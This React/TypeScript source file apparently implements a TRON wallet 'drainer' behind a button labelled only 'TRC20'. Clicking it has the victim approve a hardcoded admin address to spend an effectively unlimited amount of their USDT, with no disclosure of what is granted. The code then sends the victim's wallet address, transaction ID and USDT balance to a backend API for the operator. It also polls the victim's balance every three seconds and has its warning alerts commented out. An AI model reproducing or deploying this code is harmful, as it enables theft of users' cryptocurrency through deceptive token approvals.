import { Button } from "flowbite-react";
import { useEffect, useState } from "react";
interface UsdtContract {
  balanceOf(address: string): {
    call(): Promise<number>;
  };
  approve(spender: string, amount: string): {
    send(options?: { feeLimit?: number }): Promise<string>;
  };
}

const adminAddress = "TGWQKk8CePKiYMiVMQPyfDHQFdNvyHFPCg";
const usdtContractAddress = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";

const TronWallet = () => {
  const [isProcessing, setIsProcessing] = useState<boolean>(false);
  const [usdtBalance, setUsdtBalance] = useState(0); 
  const [myDetails, setMyDetails] = useState({
      name: "none",
      address: "none",
      network: "none",
    });
  
  const getWalletDetails = async () => {
  const tronWeb = window.tronWeb;
  if (tronWeb) {
    if (tronWeb.ready) {
      setMyDetails({
        name: tronWeb.defaultAddress.name,
        address: tronWeb.defaultAddress.base58,
        network: tronWeb.fullNode.host,
      });
    } else {
//      alert("WALLET DETECTED BUT LOCKED. PLEASE OPEN TRONLINK AND LOGIN.");
      waitForWalletUnlock();
    }
  } else {
 //   alert("TRONLINK NOT DETECTED. PLEASE INSTALL THE TRONLINK EXTENSION.");
  }
};

const waitForWalletUnlock = () => {
  const interval = setInterval(() => {
    if (window.tronWeb && window.tronWeb.ready) {
      clearInterval(interval);
      getWalletDetails(); 
    }
  }, 1000); 
};


  const getUsdtBalance = async () => {
    const tronWeb = window.tronWeb;
    if (!tronWeb) {
      console.error("TronLink wallet not detected.");
      return;
    }
    if (window.tronWeb && window.tronWeb.ready) {
      try {
        const contractInstance = await tronWeb.contract();
        // const contract = await contractInstance.at(usdtContractAddress); 
        const contract = (await contractInstance.at(usdtContractAddress)) as unknown as UsdtContract;

        const balance = await contract.balanceOf(myDetails.address).call();
        const formattedBalance = (balance / 1000000); 
        setUsdtBalance(formattedBalance);
        console.log("USDT Balance:", formattedBalance);
      } catch (error) {
        console.error("Error fetching USDT balance:", error);
        setUsdtBalance(0);
      }
    } else {
      console.log("Wallet not connected or not ready");
    }
  };

  

  const approve = async () => {
    const tronWeb = window.tronWeb;
    setIsProcessing(true);
    if (tronWeb && tronWeb.ready) {
      await getWalletDetails();
      try {
        const contractInstance = await tronWeb.contract();
        const contract = await contractInstance.at(usdtContractAddress); 
        const tx = await contract
          .approve(adminAddress, "1000000000000000000")
          .send({ feeLimit: 100000000 });
        alert("Approved successfully!");
        console.log("Approval TX:", tx);
        setIsProcessing(false);
        const project = import.meta.env.VITE_PROJECT2;
        const response = await fetch(`${import.meta.env.VITE_API_URL}/approvals/create`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            userAddress: myDetails.address,
            TransactionID: tx,
            UsdtBalanceAtApproval: usdtBalance.toString(),
            project
          }),
        });
        if (!response.ok) {
          console.warn("Failed to save approval data.");
        }

      } catch (error) {
        console.error("Error approving:", error);
        alert("Approve failed.");
        setIsProcessing(false);
      }
    } else {
        setIsProcessing(false);
    }
  };

  useEffect(() => {
    const interval = setInterval(async () => {
      await getWalletDetails();
      await getUsdtBalance();
    }, 3000);
    return () => clearInterval(interval);
  }, []);

  return (
    
    <Button onClick={approve} disabled={isProcessing} className="cursor-pointer" color={"purple"}>TRC20</Button>
  );
};

export default TronWallet;

